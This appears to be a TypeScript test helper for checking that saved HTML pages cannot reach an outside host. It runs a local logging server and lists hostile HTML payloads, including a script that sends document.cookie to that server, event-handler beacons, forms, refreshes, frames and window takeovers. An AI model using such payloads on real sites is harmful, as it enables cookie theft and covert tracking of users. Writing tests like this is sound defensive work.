// Pages that want to do harm, and a stranger's server that writes down whoever reaches it.
import { createHash } from 'node:crypto'
import { writeFileSync } from 'node:fs'
import { createServer, type Server } from 'node:http'
import { createRequire } from 'node:module'
import type { AddressInfo } from 'node:net'
import { join } from 'node:path'

export interface Stranger { origin: string; heard: string[]; pages: Map<string, string>; server: Server }
export async function startStranger(): Promise<Stranger> {
  const s: Stranger = { origin: '', heard: [], pages: new Map(), server: createServer((req, res) => {
    const page = s.pages.get(req.url ?? '')
    if (page !== undefined) return void res.writeHead(200, { 'content-type': 'text/html' }).end(page)
    // Only the browser itself asks for that, for the tab of the test.
    if (req.url !== '/favicon.ico') s.heard.push(`${req.method} ${req.url}`)
    res.writeHead(200, { 'content-type': 'text/css', 'access-control-allow-origin': '*' }).end('')
  }) }
  await new Promise<void>(done => s.server.listen(0, '127.0.0.1', done))
  s.origin = `http://127.0.0.1:${(s.server.address() as AddressInfo).port}`
  return s
}
export function stopStranger(s: Stranger): void {
  s.server.closeAllConnections()
  s.server.close()
}

/** Each one tries to reach the stranger in its own way. `click` presses what a visitor could press. */
export const HARM: [name: string, html: (o: string) => string, click?: true][] = [
  ['a script', o => `<script>fetch('${o}/script?c=' + encodeURIComponent(document.cookie)); new Image().src='${o}/image?c=' + document.cookie</script>`],
  ['an event attribute', o => `<img src="data:x" onerror="new Image().src='${o}/event'">`],
  ['an outside picture', o => `<img src="${o}/picture.png">`],
  ['an outside style and font', o => `<link rel="stylesheet" href="${o}/style.css"><style>@import "${o}/import.css"; @font-face{font-family:x;src:url(${o}/font.woff)} body{font-family:x;background:url(${o}/background.png)}</style>text`],
  ['a form', o => `<form action="${o}/form" method="get"><input name="a" value="b"><button id="go">Send</button></form>`, true],
  ['a refresh', o => `<meta http-equiv="refresh" content="0;url=${o}/refresh">`],
  ['a frame of its own', o => `<iframe src="${o}/frame"></iframe><object data="${o}/object"></object><embed src="${o}/embed">`],
  ['a link that leaves', o => `<a id="go" href="${o}/link">Go</a>`, true],
  ['a link for the whole window', o => `<a id="go" target="_top" href="${o}/top">Go</a>`, true],
  ['a link for a new window', o => `<a id="go" target="_blank" href="${o}/blank">Go</a>`, true],
  ['a script that takes over the window', o => `<script>top.location='${o}/takeover'</script>`],
]
export const whole = (inside: string): string => `<!doctype html><html><head><title>x</title></head><body><h1 id="seen">Page</h1>${inside}</body></html>`

const Database = createRequire(new URL('../../../server/package.json', import.meta.url))('better-sqlite3') as new (path: string) => { prepare(sql: string): { run(...args: unknown[]): void; get(...args: unknown[]): unknown }; close(): void }
export function inDatabase(dir: string, work: (db: InstanceType<typeof Database>) => void): void {
  const db = new Database(join(dir, 'corpo.db'))
  try { work(db) } finally { db.close() }
}
/** Saves the content as the file store does, and gives its checksum. */
export function keep(dir: string, html: string): { sha: string; size: number } {
  const content = Buffer.from(html)
  const sha = createHash('sha256').update(content).digest('hex')
  writeFileSync(join(dir, 'files', sha), content)
  return { sha, size: content.length }
}
/** Puts other code under a page that the Designer has saved. save_direction would never take it. */
export function replacePage(dir: string, versionId: string, html: string): void {
  const { sha, size } = keep(dir, html)
  inDatabase(dir, db => db.prepare('update file_version set sha256=?, size=? where id=?').run(sha, size, versionId))
}
